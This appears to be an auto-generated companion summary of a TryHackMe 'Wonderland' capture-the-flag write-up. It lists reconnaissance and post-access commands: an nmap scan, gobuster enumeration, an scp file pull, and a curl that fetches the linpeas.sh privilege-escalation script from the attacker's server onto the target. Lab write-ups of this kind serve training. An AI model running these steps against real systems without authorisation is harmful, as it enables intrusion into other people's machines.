# Wonderland

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-628643ABDD97DF10`
> Repository: Slowdeb/Tryhackme
> Original path: Wonderland.md
> Source: https://github.com/Slowdeb/Tryhackme/blob/807db1d1d877ac045e0523a5e2aa5c4c3f273452/Wonderland.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** medium

## Description

Public write-up for Wonderland.

## Concept

Reproduce the documented solution for Wonderland and recover the flag.

## Objective

Reproduce the documented solution for Wonderland and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

nmap, gobuster, curl, python, strings, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
nmap -sV -sC -p- {target_ip} -oN nmap.txt

-sV    →  Probe open ports to determine service
-sC    →  Scan using the default set of scripts
-p-    →  Scan all ports
-oN    →  Save the ouput of the scan in a file
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
gobuster dir --wordlist /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt --url http://{target_ip} -x .txt,.cgi,.php,.log,.bak,.xxx,.old

dir             → Uses directory/file enumeration mode
--wordlist      → Path to wordslist
--url           → specifies the path of the target url we want to find any hidden directories
-x              → Search for all files with the specified extentions
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
scp alice@{target_ip}:/home/rabbit/teaParty .
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
python -m SimpleHTTPServer
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
curl http://yourmachineip:8000/linpeas.sh -o linpeas.sh
```

## Source

- Repository: `Slowdeb/Tryhackme`
- Path: `Wonderland.md`
- Commit: `807db1d1d877ac045e0523a5e2aa5c4c3f273452`
- URL: https://github.com/Slowdeb/Tryhackme/blob/807db1d1d877ac045e0523a5e2aa5c4c3f273452/Wonderland.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
